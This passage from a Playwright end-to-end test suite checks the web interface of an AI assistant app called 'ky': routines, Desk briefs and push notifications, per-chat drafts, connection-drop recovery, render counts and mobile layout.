  await digestRow.getByRole("button", { name: new RegExp(digest) }).click();
  await expect(page).toHaveURL(new RegExp(`routines=${digestId}`));
  await expect(digestRow).toContainText("No runs yet");

  // Three runs of the digest, one after another, give it a history.
  for (const count of [1, 2, 3]) {
    await digestRow.getByRole("button", { name: "Run now" }).click();
    // A run still going would skip the next as an overlap, and run now's slot is a second, so each waits.
    await expect(digestRow.getByRole("option", { name: /^Succeeded/ })).toHaveCount(count, { timeout: 30_000 });
    await page.waitForTimeout(1_100);
  }

  await expect(digestRow.getByRole("listbox", { name: "Recent runs" }).getByRole("option", { selected: true })).toHaveCount(1);
  await expect(digestRow.getByRole("region", { name: "Latest run" })).toContainText("Succeeded");
  await expect(digestRow).toContainText("Last run today");
  await expect(digestRow.getByRole("switch")).toHaveAttribute("aria-checked", "true");

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/routine-open.png` });

  // A live run: the row says what it's doing, the sidebar pulses, Stop ends it, and a stop is no failure.
  const triageRow = routines.getByRole("listitem", { name: triage });
  await triageRow.getByRole("button", { name: new RegExp(triage) }).click();
  await expect(digestRow.getByRole("region", { name: "Latest run" })).toHaveCount(0);
  await triageRow.getByRole("button", { name: "Run now" }).click();
  await expect(triageRow.getByRole("button", { name: "Stop" })).toBeVisible({ timeout: 30_000 });
  await expect(triageRow).toContainText("Running");
  await expect(sidebar.getByRole("status", { name: "A routine is running" })).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/routine-running.png` });

  await triageRow.getByRole("button", { name: "Stop" }).click();
  await expect(triageRow.getByRole("button", { name: "Run now" })).toBeVisible();
  await expect(triageRow.getByRole("region", { name: "Latest run" })).toContainText("Stopped");
  await release(page);
  await expect(triageRow.getByRole("region", { name: "Latest run" })).toContainText("Stopped");
  await expect(sidebar.getByRole("status", { name: "A routine is running" })).toHaveCount(0);
  await expect(routines).not.toContainText("failed this week");

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/routine-stopped.png` });

  // The switch pauses it, and the head counts one fewer on schedule.
  await triageRow.getByRole("switch").click();
  await expect(triageRow.getByRole("switch")).toHaveAttribute("aria-checked", "false");
  await expect(triageRow).toContainText("Paused");
});

test("lists browser logins by owner, and Move to gives one to another owner", async ({ page }) => {
  const kept = {
    logins: [
      { owner: "ky", site: "mail.test", cookies: 2, updatedAt: Date.now() },
      { owner: "fin", site: "bank.test", cookies: 1, updatedAt: Date.now() }
    ],
    owners: ["ky", "fin"]
  };

  const moves: string[] = [];

  await page.route("**/api/browse/logins", (route) => route.fulfill({ json: kept }));
  await page.route("**/api/browse/logins/*/*/move", async (route) => {
    moves.push(`${new URL(route.request().url()).pathname} ${route.request().postData() ?? ""}`);
    await route.fulfill({ json: { said: "mail.test's login is @fin's now." } });
  });
  await open(page);
  await settings(page, "Webhooks");
  const logins = panel(page).locator("#settings-browser-logins");

  await expect(logins.locator('[data-owner="ky"] [data-login="mail.test"]')).toBeVisible();
  await expect(logins.locator('[data-owner="fin"] [data-login="bank.test"]')).toBeVisible();
  await expect(logins.getByText("@fin's browser")).toBeVisible();
  await logins.scrollIntoViewIfNeeded();
  await page.screenshot({ path: "test-results/web/browser-logins-owners.png" });

  await logins.getByRole("combobox", { name: "Move mail.test to" }).selectOption("fin");
  await expect.poll(() => moves).toEqual(['/api/browse/logins/ky/mail.test/move {"to":"fin"}']);
});

test("a look's push opens the intended Desk brief and sends the chosen option to chat", async ({ page, context }, info) => {
  await open(page);
  await context.grantPermissions(["notifications"], { origin: new URL(page.url()).origin });
  const tag = crypto.randomUUID().slice(0, 8);
  const title = `Maya's invite ${tag}`;
  const subtitle = "Two verified times are free";
  const reply = "Send Maya the Wednesday 2:30 PM invite.";
  const other = `Review a renewal ${tag}`;
  const desk = page.getByRole("region", { name: "Desk", exact: true });
  const nav = page.getByRole("navigation", { name: "Chats" });

  // A higher-priority card would be first if the notification's target were ignored.
  await send(page, `tool desk_brief ${JSON.stringify({ kind: "alert", title: other, subtitle: "Requires review" })}`);
  await expect(page.getByText(/tool said: Posted brief/).last()).toContainText(other);

  const row = {
    ref: `brief:${tag}`,
    needed: "pick a time for Maya",
    current: subtitle,
    action: "brief",
    kind: "decision",
    title: `Maya's\ninvite ${tag}`,
    subtitle,
    options: [
      { label: "Tue 10:00 AM", reply: "Send Maya the Tuesday 10:00 AM invite." },
      { label: "Wed 2:30 PM", reply }
    ]
  };

  await send(page, `look> ${JSON.stringify(row)}`);
  await expect(chat(page).getByText(/^echo: look> /).last()).toContainText(tag);

  const { device, keys, auth } = await aDevice("https://push.test/browser");
  const query = new URLSearchParams({ p256dh: device.p256dh, auth: device.auth });
  expect((await page.request.post(`/test/push-device?${query}`)).status()).toBe(204);
  const cdp = await context.newCDPSession(page);

  try {
    expect((await page.request.post("/test/look?time=08:00")).status()).toBe(204);
    const captured = await page.request.get("/test/push-device");
    expect(captured.status()).toBe(200);
    const data = await openPush(new Uint8Array(await captured.body()), keys, auth);
    const [pushedTitle, address = "", body] = data.split("\n");
    expect(pushedTitle).toBe(title);
    expect(address).toMatch(/^\/\?desk=.+/);
    expect(body).toBe(subtitle);

    const origin = new URL(page.url()).origin;

    const registered = new Promise<string>((resolve) => {
      cdp.on("ServiceWorker.workerRegistrationUpdated", ({ registrations }) => {
        const found = registrations.find((each) => each.scopeURL === `${origin}/` && !each.isDeleted);

        if (found) resolve(found.registrationId);
      });
    });

    await cdp.send("ServiceWorker.enable");
    await page.evaluate(async () => {
      await navigator.serviceWorker.register("/sw.js");
      await navigator.serviceWorker.ready;
    });
    const registrationId = await registered;
    const worker = context.serviceWorkers().find((each) => each.url().endsWith("/sw.js")) ?? (await context.waitForEvent("serviceworker"));

    const tap = async () => {
      await cdp.send("ServiceWorker.deliverPushMessage", { origin, registrationId, data });
      await expect.poll(() => worker.evaluate(async () => (await registration.getNotifications()).map((notice) => notice.title))).toContain(title);
      await worker.evaluate(async (name) => {
        const notification = (await registration.getNotifications()).find((notice) => notice.title === name);
        const waits: Promise<unknown>[] = [];

        if (!notification) throw new Error("Desk notification is missing.");
        self.dispatchEvent(Object.assign(new Event("notificationclick"), { notification, waitUntil: (work: Promise<unknown>) => waits.push(work) }));
        await Promise.all(waits).catch((error: Error) => {
          // Chromium denies focus without a real OS click. The worker posts the route before asking for focus.
          if (error.name !== "InvalidAccessError") throw error;
        });
      }, title);
    };

    await nav.getByRole("button", { name: /^Desk/ }).click();
    await expect(desk.getByRole("listitem").filter({ hasText: `Review a renewal ${tag}` })).toBeVisible();
    await page.evaluate(() => Object.assign(window, { notReloaded: true }));
    await tap();
    await expect(page).toHaveURL(`${origin}${address}`);
    // With nothing more to read it has no toggle; the row itself is marked as the one opened.
    const maya = desk.getByRole("listitem").filter({ hasText: new RegExp(`Maya.s\\s+invite ${tag}`) });
    await expect(maya).toBeVisible();
    await expect(maya).toHaveAttribute("data-open", "true");
    expect(await page.evaluate(() => "notReloaded" in window)).toBe(true);

    // The same notification is also a request to show the row again.
    await tap();
    await expect(maya).toBeVisible();
    await expect(maya).toHaveAttribute("data-open", "true");

    if (process.env.KY_SHOTS) await page.screenshot({ path: info.outputPath("brief-light.png"), animations: "disabled" });

    await page.evaluate(() => localStorage.setItem("theme", "dark"));
    await page.reload();
    await expect(maya).toHaveAttribute("data-open", "true");

    // The row's own actions sit inline: pick an option, and the brief is handled.
    if (process.env.KY_SHOTS) await page.screenshot({ path: info.outputPath("brief-dark-action.png"), animations: "disabled" });
    await desk.getByRole("button", { name: "Wed 2:30 PM" }).click();
    await expect(desk.getByText(/Handled today \(\d+\)/)).toBeVisible();
    await expect(desk.getByRole("listitem").filter({ hasText: `Review a renewal ${tag}` })).toBeVisible();

    await page.goto("/");
    await expect(chat(page).getByText(`echo: [Desk brief "${title}"] ${reply}`, { exact: true })).toBeVisible();
    await page.goto(address);
    await expect(desk.getByText(/Handled today \(\d+\)/)).toBeVisible();
    await expect(desk.getByText("Wed 2:30 PM")).toBeVisible();
  } finally {
    await page.request.delete("/test/push-device");
    await cdp.detach();
  }
});

test("a thumb clears a Desk brief in its place, with Undo for both, and Handled still changes and takes back the rating", async ({ page }) => {
  await open(page);
  const tag = crypto.randomUUID().slice(0, 8);

  for (const title of [`Third ${tag}`, `Second ${tag}`, `First ${tag}`]) {
    await send(page, `tool desk_brief ${JSON.stringify({ kind: "alert", title, subtitle: "Requires review" })}`);
    await expect(page.getByText(/tool said: Posted brief/).last()).toContainText(title);
  }

  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: /^Desk/ }).click();
  const briefs = page.getByRole("region", { name: "Briefs" }).getByRole("listitem").filter({ hasText: tag });
  const row = page.getByRole("region", { name: "Desk", exact: true }).getByRole("listitem").filter({ hasText: `Second ${tag}` });
  const thumb = (name: string) => row.getByRole("button", { name, exact: true });

  // 👍: one line in the row's place, which the keyboard is on; Undo takes back the rating and the Done.
  await thumb("Useful").press("Enter");
  await expect(briefs.nth(1).getByRole("status")).toHaveText("Cleared · useful");
  await expect(briefs.nth(1)).toContainText(`Second ${tag}`);
  await expect(thumb("Undo")).toBeFocused();
  await page.keyboard.press("Enter");
  await expect(thumb("Done")).toBeVisible();
  await expect(thumb("Useful")).toHaveAttribute("aria-pressed", "false");

  // 👎: it asks why, and waits as long as the user is answering.
  await thumb("Unnecessary").click();
  await expect(row.getByRole("status")).toHaveText("Cleared · not useful");
  await expect(row.getByRole("textbox", { name: "Why unnecessary" })).toBeFocused();
  await page.waitForTimeout(7_000);
  await page.keyboard.type("Already signed");
  await thumb("Send").click();
  await expect(row.getByRole("textbox")).toHaveCount(0);

  // Then it is handled, and the keyboard is on the brief that took its place.
  await expect(briefs).toHaveCount(2, { timeout: 10_000 });
  await expect.poll(() => page.evaluate(() => document.activeElement?.closest("li")?.textContent ?? "")).toContain(`Third ${tag}`);
  await page.getByText(/Handled today \(\d+\)/).click();
  await row.getByRole("button", { name: new RegExp(`Second ${tag}`) }).click();
  await expect(thumb("Unnecessary")).toHaveAttribute("aria-pressed", "true");
  await thumb("Useful").click();
  await expect(thumb("Useful")).toHaveAttribute("aria-pressed", "true");
  await expect(thumb("Unnecessary")).toHaveAttribute("aria-pressed", "false");
  await thumb("Useful").click();
  await expect(thumb("Useful")).toHaveAttribute("aria-pressed", "false");
  await thumb("Undo").click();
  await expect(thumb("Done")).toBeVisible();

  // Never again is one tap in the same step, and Undo takes it back with the rest.
  await thumb("Unnecessary").click();
  await thumb("Don't bring this up again").click();
  await expect(row.getByRole("status")).toHaveText("ky won't raise this again");
  await thumb("Undo").click();
  await expect(thumb("Done")).toBeVisible();
  await expect(thumb("Unnecessary")).toHaveAttribute("aria-pressed", "false");
});

test("keeps a separate draft per chat across chat switches and pages, cleared only on send or reload", async ({ page }) => {
  await open(page);
  const nav = page.getByRole("navigation", { name: "Chats" });

  // Main chat: text and an attached image.
  await composer(page).fill("main draft");
  const chooser = page.waitForEvent("filechooser");
  await page.getByRole("button", { name: "Attach images" }).click();
  await (await chooser).setFiles([{ name: "pixel.png", mimeType: "image/png", buffer: PIXEL }]);
  await expect(page.getByRole("list", { name: "Images to send" }).getByRole("img")).toHaveCount(1);

  // Starting a side chat gives it its own empty draft.
  await nav.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const sideUrl = page.url();
  await expect(composer(page)).toHaveValue("");
  await expect(page.getByRole("list", { name: "Images to send" })).toBeHidden();

  await composer(page).fill("side draft");

  // Visiting Desk, Routines, Skills and Artifacts keeps the draft.
  await nav.getByRole("button", { name: /^Desk/ }).click();
  await expect(page.getByRole("region", { name: "Desk", exact: true })).toBeVisible();
  await nav.getByRole("button", { name: "Routines" }).click();
  await expect(page.getByRole("heading", { name: "Routines", level: 1 })).toBeVisible();
  await nav.getByRole("button", { name: "Skills" }).click();
  await expect(page.getByRole("region", { name: "Skills" })).toBeVisible();
  await nav.getByRole("button", { name: "Artifacts" }).click();
  await expect(page.getByRole("region", { name: "Artifacts" })).toBeVisible();

  await nav.getByRole("button", { name: /^New chat/ }).first().click();
  await expect(page).toHaveURL(sideUrl);
  await expect(composer(page)).toHaveValue("side draft");

  // Main chat still holds both its text and its image.
  await nav.getByRole("button", { name: /^Main chat/ }).click();
  await expect(composer(page)).toHaveValue("main draft");
  await expect(page.getByRole("list", { name: "Images to send" }).getByRole("img")).toHaveCount(1);

  // Sending clears only this chat's draft.
  await composer(page).press("Enter");
  await expect(page.getByText("echo: main draft")).toBeVisible();
  await expect(composer(page)).toHaveValue("");
  await expect(page.getByRole("list", { name: "Images to send" })).toBeHidden();

  await nav.getByRole("button", { name: /^New chat/ }).first().click();
  await expect(composer(page)).toHaveValue("side draft");

  // No storage beyond the page: a reload starts empty.
  await page.reload();
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  await expect(composer(page)).toHaveValue("");
});

test("a queued message taken back to edit keeps its words when the connection drops before ky answers", async ({ page }) => {
  let asked: string | null = null;
  // Only the first answer is lost: the retry's gets through.
  let cut = false;
  let connections = 0;
  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (socket) => {
    connections++;
    const server = socket.connectToServer();
    socket.onMessage((message) => {
      const id = /"type":"withdraw"/.test(String(message)) ? /"id":"([^"]+)"/.exec(String(message))?.[1] : undefined;

      if (id !== undefined && !cut) asked = id;
      server.send(message);
    });
    server.onMessage((message) => {
      const frame = decodeServerFrame(String(message));

      if (asked !== null && frame?.type === "result" && frame.id === asked) {
        asked = null;
        cut = true;
        void socket.close();
      } else socket.send(message);
    });
  });
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await send(page, "gate");
  await expect(composer(page)).toHaveAttribute("placeholder", "Steer the running turn");
  await send(page, "words to edit");
  const before = connections;
  await page.getByRole("region", { name: "Queued messages" }).getByRole("button", { name: "Edit queued message: words to edit" }).click();
  await expect.poll(() => connections).toBeGreaterThan(before);
  await release(page);
  const kept = async () => (await composer(page).inputValue()) === "words to edit" || (await chat(page).getByText("words to edit", { exact: true }).count()) > 0;
  await expect.poll(kept, { timeout: 15_000 }).toBe(true);
});

test("a reason typed for a rating survives a dropped connection, and the keyboard goes to the next brief", async ({ page }) => {
  const net = await network(page);
  await open(page);
  const tag = crypto.randomUUID().slice(0, 8);

  for (const title of [`First ${tag}`, `Second ${tag}`]) {
    await send(page, `tool desk_brief ${JSON.stringify({ kind: "alert", title, subtitle: "Requires review" })}`);
    await expect(page.getByText(/tool said: Posted brief/).last()).toContainText(title);
  }

  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: /^Desk/ }).click();
  const desk = page.getByRole("region", { name: "Desk", exact: true });
  const row = desk.getByRole("listitem").filter({ hasText: `First ${tag}` });
  const reason = row.getByRole("textbox", { name: "Why unnecessary" });

  await row.getByRole("button", { name: "Unnecessary", exact: true }).click();
  await reason.fill("Already signed");

  // ky's answer never comes: the words stay for another try.
  net.freeze(net.connections.at(-1)!);
  await row.getByRole("button", { name: "Send" }).click();
  await net.offline();
  await expect(reason).toHaveValue("Already signed");
  net.faults.connect = null;

  // The Desk has no pill to say it is back: Send is taken once it is.
  await expect(async () => {
    if (await reason.isVisible()) await row.getByRole("button", { name: "Send" }).click({ timeout: 1_000 });
    await expect(reason).toHaveCount(0, { timeout: 2_000 });
  }).toPass({ timeout: 30_000 });
  await expect(row).toHaveCount(0, { timeout: 10_000 });
  expect(await page.evaluate(() => document.activeElement?.closest("li, h1") !== null)).toBe(true);
});

test("does not refetch inbound credential asks on streamed updates, and refetches once messages change", async ({ page }) => {
  let clientSocket: WebSocketRoute | null = null;
  // The stack is shared: what earlier tests left running mustn't reach the page while this one counts.
  let quiet = false;
  let asks = 0;

  page.on("request", (request) => {
    if (request.url().includes("/api/inbound/asks")) asks++;
  });

  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (socket) => {
    clientSocket = socket;
    const server = socket.connectToServer();
    socket.onMessage((message) => server.send(message));
    server.onMessage((message) => {
      const type = decodeServerFrame(String(message))?.type;

      if (!quiet || type !== "events") socket.send(message);
    });
  });

  await open(page);
  await expect.poll(() => asks).toBeGreaterThanOrEqual(1);
  quiet = true;

  const push = (events: readonly JsonValue[]) => clientSocket!.send(JSON.stringify({ type: "events", session: "main", events }));

  const partial = {
    role: "assistant",
    content: [{ type: "text", text: "streamed" }],
    api: "openai-responses",
    provider: "workers-ai",
    model: "test",
    usage: { input: 0, output: 0, cacheRead: 0, cacheWrite: 0, totalTokens: 0, cost: { input: 0, output: 0, cacheRead: 0, cacheWrite: 0, total: 0 } },
    stopReason: "stop",
    timestamp: Date.now()
  };

  push([{ type: "run_start" }, { type: "message_start", message: partial }]);
  await expect(chat(page).getByText("streamed", { exact: true })).toBeVisible();
  // The chat's own first load has asked by now.
  const settled = asks;

  for (const [delta, expected] of [
    [" one", "streamed one"],
    [" two", "streamed one two"],
    [" three", "streamed one two three"]
  ] as const) {
    push([{ type: "message_update", changes: [{ type: "text_delta", contentIndex: 0, delta }] }]);
    await expect(chat(page).getByText(expected, { exact: true })).toBeVisible();
  }

  expect(asks).toBe(settled);

  // When a message actually lands in the transcript, InboundCards checks once.
  const finalMessage = { ...partial, content: [{ type: "text", text: "streamed one two three" }] };
  push([
    { type: "message_end", entry: { id: 999_999, kind: "message", createdAt: Date.now(), model: [finalMessage] } },
    { type: "run_end" }
  ]);
  await expect.poll(() => asks).toBe(settled + 1);
});

test("does not redraw the sidebar while typing or streaming", async ({ page }) => {
  let clientSocket: WebSocketRoute | null = null;
  // The stack is shared: what earlier tests left running mustn't reach the page while this one counts.
  let quiet = false;

  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (socket) => {
    clientSocket = socket;
    const server = socket.connectToServer();
    socket.onMessage((message) => server.send(message));
    server.onMessage((message) => {
      const type = decodeServerFrame(String(message))?.type;

      if (!quiet || type !== "events") socket.send(message);
    });
  });

  await open(page);
  quiet = true;

  // Count Sidebar commits via React's commit hook (a memo bailout reuses the same Sidebar fiber object).
  await page.evaluate(`(() => {
    const nav = document.querySelector('nav[aria-label="Chats"]');
    const findSidebar = (root) => {
      const stack = [root];
      while (stack.length > 0) {
        const fiber = stack.pop();
        if (!fiber) continue;
        if (fiber.stateNode === nav) return fiber.return;
        if (fiber.sibling) stack.push(fiber.sibling);
        if (fiber.child) stack.push(fiber.child);
      }
      return null;
    };
    const hook = window.__REACT_DEVTOOLS_GLOBAL_HOOK__;
    const rootEl = document.getElementById("root");
    const containerKey = Object.keys(rootEl).find((k) => k.startsWith("__reactContainer$"));
    let last = containerKey ? findSidebar(rootEl[containerKey].stateNode.current) : null;
    let count = 0;
    document.documentElement.dataset.sidebarRenders = "0";
    const prev = hook.onCommitFiberRoot;
    hook.onCommitFiberRoot = function (id, root, ...rest) {
      if (prev) prev.call(this, id, root, ...rest);
      const sidebar = findSidebar(root.current);
      if (sidebar && sidebar !== last) {
        last = sidebar;
        count++;
        document.documentElement.dataset.sidebarRenders = String(count);
      }
    };
  })()`);

  const sidebarRenders = () => page.evaluate(() => Number(document.documentElement.dataset.sidebarRenders ?? "0"));

  // What the page was still loading as it opened may draw the sidebar: count from when it has been still for a second.
  let settled = -1;
  await expect
    .poll(
      async () => {
        const before = settled;
        settled = await sidebarRenders();

        return settled === before;
      },
      { intervals: [1_000] }
    )
    .toBe(true);

  // Prime `last` with the current Sidebar fiber on the first commit or read before typing.
  await composer(page).click();
  await composer(page).pressSequentially("typing without redrawing sidebar");
  await expect(composer(page)).toHaveValue("typing without redrawing sidebar");
  expect(await sidebarRenders()).toBe(settled);

  const push = (events: readonly JsonValue[]) => clientSocket!.send(JSON.stringify({ type: "events", session: "main", events }));

  const partial = {
    role: "assistant",
    content: [{ type: "text", text: "alpha" }],
    api: "openai-responses",
    provider: "workers-ai",
    model: "test",
    usage: { input: 0, output: 0, cacheRead: 0, cacheWrite: 0, totalTokens: 0, cost: { input: 0, output: 0, cacheRead: 0, cacheWrite: 0, total: 0 } },
    stopReason: "stop",
    timestamp: Date.now()
  };

  push([{ type: "run_start" }, { type: "message_start", message: partial }]);
  await expect(chat(page).getByText("alpha", { exact: true })).toBeVisible();

  for (const [delta, expected] of [
    [" beta", "alpha beta"],
    [" gamma", "alpha beta gamma"],
    [" delta", "alpha beta gamma delta"]
  ] as const) {
    push([{ type: "message_update", changes: [{ type: "text_delta", contentIndex: 0, delta }] }]);
    await expect(chat(page).getByText(expected, { exact: true })).toBeVisible();
  }

  expect(await sidebarRenders()).toBe(settled);

  // Sanity check: changing a sidebar prop (opening a side chat) still redraws it.
  quiet = false;
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  expect(await sidebarRenders()).toBeGreaterThan(settled);
});

test("fills a form's main button with ink, and keeps it filled under the pointer", async ({ page }) => {
  await open(page);
  await settings(page, "Spend");
  await panel(page).getByLabel("Daily cap in dollars").fill("5");
  const main = panel(page).getByRole("button", { name: "Set cap" });

  // The page's own ink and surface, as the browser reads them.
  const [ink, surface] = await main.evaluate((button): string[] => ["--ink", "--surface"].map((token) => {
    const probe = document.createElement("i");
    probe.style.color = `var(${token})`;
    button.insertAdjacentElement("afterend", probe);
    const colour = getComputedStyle(probe).color;
    probe.remove();

    return colour;
  }));

  await expect(main).toHaveCSS("background-color", ink!);
  await expect(main).toHaveCSS("color", surface!);
  await main.hover();
  await expect(main).not.toHaveCSS("background-color", ink!);
  // Still nearer ink than the grey a plain button turns.
  await expect.poll(() => main.evaluate((button): number => {
    const context = Object.assign(document.createElement("canvas"), { width: 1, height: 1 }).getContext("2d")!;
    context.fillStyle = getComputedStyle(button).backgroundColor;
    context.fillRect(0, 0, 1, 1);

    return context.getImageData(0, 0, 1, 1).data[0]!;
  })).toBeLessThan(100);
});

test.describe("on a phone", () => {
  test.use({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });

  /** The sizes under 16px among the text fields on screen: iOS zooms the page into those. */
  const small = (page: Page) =>
    page.locator("input:not([type=checkbox], [type=file]), textarea, select").evaluateAll((fields): string[] =>
      fields
        .filter((field) => field.checkVisibility() && Number.parseFloat(getComputedStyle(field).fontSize) < 16)
        .map((field) => String(field.getAttribute("aria-label") ?? field.className))
    );

  test("keeps Tab out of the closed chats drawer, and lets it back in when open or beside the chat", async ({ page }) => {
    await open(page);
    const inDrawer = () => page.evaluate(() => document.activeElement?.closest(".sidebar-slot") !== null);

    for (let press = 0; press < 4; press++) {
      await page.keyboard.press("Tab");
      expect(await inDrawer()).toBe(false);
    }

    const chats = page.getByRole("navigation", { name: "Chats" });
    await page.getByRole("button", { name: "Chats", exact: true }).click();
    await chats.getByRole("button", { name: "Skills" }).focus();
    expect(await inDrawer()).toBe(true);
    await page.keyboard.press("Escape");
    await expect.poll(inDrawer).toBe(false);

    // Turned or widened until the sidebar sits beside the chat, it works again.
    await page.setViewportSize({ width: 1280, height: 860 });
    await expect(page.locator(".sidebar-slot")).not.toHaveAttribute("inert");
    await chats.getByRole("button", { name: "Skills" }).focus();
    expect(await inDrawer()).toBe(true);
  });

  test("keeps each page's head clear of the status bar and the notch", async ({ page }) => {
    const device = await page.context().newCDPSession(page);
    await device.send("Emulation.setSafeAreaInsetsOverride", { insets: { top: 47, bottom: 34 } });
    await signIn(page);

    for (const [path, name] of [["/?skills=all", "Skills"], ["/?artifacts=all", "Artifacts"], ["/?routines", "Routines"], ["/?desk", "Desk"]] as const) {
      await page.goto(path);
      const menu = page.getByRole("region", { name }).getByRole("button", { name: "Chats", exact: true });
      await expect(menu).toBeVisible();
      expect((await menu.boundingBox())!.y, name).toBeGreaterThanOrEqual(47);
    }

    await device.send("Emulation.setSafeAreaInsetsOverride", { insets: { left: 59, right: 59, bottom: 21 } });
    await page.setViewportSize({ width: 844, height: 390 });
    expect((await page.getByRole("region", { name: "Desk" }).getByRole("button", { name: "Chats", exact: true }).boundingBox())!.x).toBeGreaterThanOrEqual(59);
  });

  test("keeps the composer's text at 16px held sideways", async ({ page }) => {
    await page.setViewportSize({ width: 844, height: 390 });
    await open(page);
    await expect(composer(page)).toHaveCSS("font-size", "16px");
  });

  test("gives every field 16px text, so iOS doesn't zoom in", async ({ page }) => {
    await signIn(page);
    await page.goto("/?skills=all");
    await expect(page.getByRole("searchbox")).toHaveCSS("font-size", "16px");
    await page.goto("/");
    await page.getByRole("button", { name: /^ky: Connected/ }).click();

    for (const row of ["Spend", "Subscriptions", "Providers", "Tools"]) {
      await settings(page, row);
      // An Executor an earlier test connected shows its row, with no form.
      await expect(panel(page).locator("input, select, #settings-executor button").first()).toBeVisible();
      expect(await small(page), row).toEqual([]);
    }
  });
});

// Last, since the stack is shared: its failed run stays in the task list, and earlier tests count on none having failed.
test("a routine's failed run says so in plain words on the Desk, in the chat and on its page, each with a way to run it again", async ({ page }) => {
  await open(page);
  const title = `Fetch notes ${crypto.randomUUID().slice(0, 6)}`;
  const nav = page.getByRole("navigation", { name: "Chats" });

  await nav.getByRole("button", { name: /^Routines/ }).click();
  const routines = page.getByRole("region", { name: "Routines" });
  // Through the form: the fake model would refuse a message that names this prompt.
  await routines.getByRole("button", { name: "New routine" }).click();
  await page.getByRole("textbox", { name: "Title" }).fill(title);
  await page.getByRole("textbox", { name: "Prompt" }).fill("model-refuses");
  await page.getByText("Daily", { exact: true }).click();
  await page.getByRole("button", { name: "Save", exact: true }).click();
  const row = routines.getByRole("listitem", { name: title });
  await row.getByRole("button", { name: title }).first().click();
  await row.getByRole("button", { name: "Run now" }).click();

  const latest = row.getByRole("region", { name: "Latest run" });
  await expect(latest.getByText("The model refused the request.")).toBeVisible();
  await expect(latest.getByRole("button", { name: "Run again" })).toBeVisible();
  await expect(latest.getByText("The fake model refuses this prompt.")).toHaveCount(0);
  await latest.getByRole("button", { name: "Show error" }).click();
  await expect(latest.getByText("The fake model refuses this prompt.")).toBeVisible();
  await expect(nav.getByRole("status", { name: "A routine failed" })).toBeVisible();

  await nav.getByRole("button", { name: /^Desk/ }).click();
  const brief = page.getByRole("region", { name: "Desk", exact: true }).getByRole("listitem").filter({ hasText: title });
  await expect(brief.getByText("The model refused the request.")).toBeVisible();
  await brief.getByRole("button", { name: "Open routine" }).click();
  await expect(latest).toBeVisible();

  await page.goto("/");
  const report = chat(page).locator(".report").filter({ hasText: title }).last();
  await expect(report).toContainText("Routine failed");
  await expect(report.getByText("The model refused the request.")).toBeVisible();
  await report.getByRole("button", { name: "Run again" }).click();
  await expect(chat(page).locator(".report").filter({ hasText: title })).toHaveCount(2);

  // A second failure in a row posts nothing more.
  await nav.getByRole("button", { name: /^Desk/ }).click();
  await expect(brief).toHaveCount(1);
});
